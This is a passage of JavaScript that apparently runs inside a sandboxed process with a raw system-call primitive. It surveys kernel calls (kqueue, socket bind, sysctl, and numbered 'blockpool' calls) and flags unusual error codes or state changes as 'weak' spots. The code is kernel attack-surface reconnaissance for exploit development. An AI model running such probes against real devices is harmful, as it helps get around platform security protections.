    famLine("pipe2", rvp, cenErr(rvp), "fds=" + f0 + "," + f1);
    const kq = has(S.kqueue) ? sc(S.kqueue).i32 : -1;
    famLine("kqueue362", kq, cenErr(kq));
    if (kq >= 0 && rvp === 0 && has(S.kevent)) {
      wipe(kv, 64);
      kv.dv.setUint32(0, f0, true); kv.dv.setUint16(8, 0xffff, true); kv.dv.setUint16(10, 0x0021, true);
      kv.dv.setUint32(32, f1, true); kv.dv.setUint16(40, 0xfffe, true); kv.dv.setUint16(42, 0x0021, true);
      const rvk = sc(S.kevent, kq, kv.at, 2, 0, 0, 0).i32;
      famLine("kevent363 add2", rvk, cenErr(rvk), "READ+WRITE");
      sc(S.close, kq);
    } else if (kq >= 0) sc(S.close, kq);
    if (rvp === 0) { sc(S.close, f0); sc(S.close, f1); }
  }

  // ---- socket 97 + loopback bind 104 -------------------------------------
  {
    const sk = has(S.socket) ? sc(S.socket, 2, 1, 0).i32 : -1;
    famLine("socket97 inet", sk, cenErr(sk));
    if (sk >= 0) {
      const sa = alloc(16);
      wipe(sa, 16);
      sa.u8[0] = 16; sa.u8[1] = 2; sa.u8[4] = 127; sa.u8[7] = 1;
      const rvb = has(104) ? sc(104, sk, sa.at, 16, 0, 0, 0).i32 : -1;
      famLine("bind104 lo:0", rvb, cenErr(rvb));
      sc(S.close, sk);
    }
  }

  // ---- sysctl by name 570 ------------------------------------------------
  if (has(570)) {
    const sn = ["kern.ostype", "kern.osrelease", "hw.ncpu"];
    const sb = alloc(0x80), ln = alloc(8);
    for (let i = 0; i < sn.length; i++) {
      wipe(sb, 0x80); wipe(ln, 8); ln.dv.setUint32(0, 0x80, true);
      const rv = sc(570, cstr(sn[i]).at, sb.at, ln.at, 0, 0, 0).i32;
      let txt = "";
      if (rv === 0) {
        const gl = ln.dv.getUint32(0, true);
        for (let k = 0; k < gl && k < 24; k++) {
          const ch = sb.u8[k];
          if (ch >= 32 && ch < 127) txt += String.fromCharCode(ch);
          else { if (k === 0 && gl === 4) txt = "int:" + sb.dv.getUint32(0, true); break; }
        }
      }
      famLine("sysctl " + sn[i], rv, cenErr(rv), txt ? '"' + txt + '"' : "");
    }
  } else {
    say("[shp] sysctl570 no-stub");
  }

  // ---- blockpool family --------------------------------------------------
  say("[shp] bp stubs " + [653, 654, 655, 657].map(function (n) { return n + ":" + (has(n) ? "y" : "n"); }).join(" "));
  if (has(653)) {
    const bfd = sc(653, 0, 0, 0, 0, 0, 0).i32;
    famLine("bp653 open", bfd, cenErr(bfd));
    if (bfd >= 0) {
      const w0 = sc(654, 0, 0x1000, 0, 0, 0, 0).i32;
      const w0e = cenErr(w0);
      famLine("bp654 pre", w0, w0e);
      if (has(629)) { const s1 = sc(629, 0, 0x1000, 0, 0, 0, 0).i32; famLine("seed629", s1, cenErr(s1)); if (s1 >= 0) sc(S.close, s1); }
      if (has(533)) { const s2 = sc(533, 0, 0x1000, 0, 0, 0, 0).i32; famLine("seed533", s2, cenErr(s2)); if (s2 >= 0) sc(S.close, s2); }
      const w1 = sc(654, 0, 0x1000, 0, 0, 0, 0).i32;
      const w1e = cenErr(w1);
      famLine("bp654 post", w1, w1e, (w1 !== w0 || w1e !== w0e) ? "STATE CHANGED" : "same");
      if (w1 !== w0 || w1e !== w0e) {
        weak.push("blockpool state change e" + w0e + " -> e" + w1e);
        say("[shp] *** POOL STATE CHANGED " + w0 + "/e" + w0e + " -> " + w1 + "/e" + w1e);
      }
      sc(S.close, bfd);
    }
  }

  // ---- summary -----------------------------------------------------------
  say("=== CENSUS DONE ===");
  say("[cen] listed=" + names.length + " attempted=" + seen + " opened=" + opened + " weak=" + weak.length);
  for (let i = 0; i < weak.length && i < 40; i++) say("[cen] WEAK " + weak[i]);
  if (!weak.length) say("[cen] no answer outside {EPERM,ENOENT,ENOMEM,EACCES,EBUSY,EEXIST,ENODEV,ENOTDIR,EINVAL,ENOTTY,ENOSYS}");
  say("[shp] live=" + live.length + (live.length ? " (" + live.slice(0, 12).join(", ") + ")" : ""));
  try { if (host().state) host().state("scan done - weak=" + weak.length, weak.length ? "warn" : "ok"); } catch (e) {}
  return { ok: true, weak: weak.length, listed: names.length, opened: opened };
}
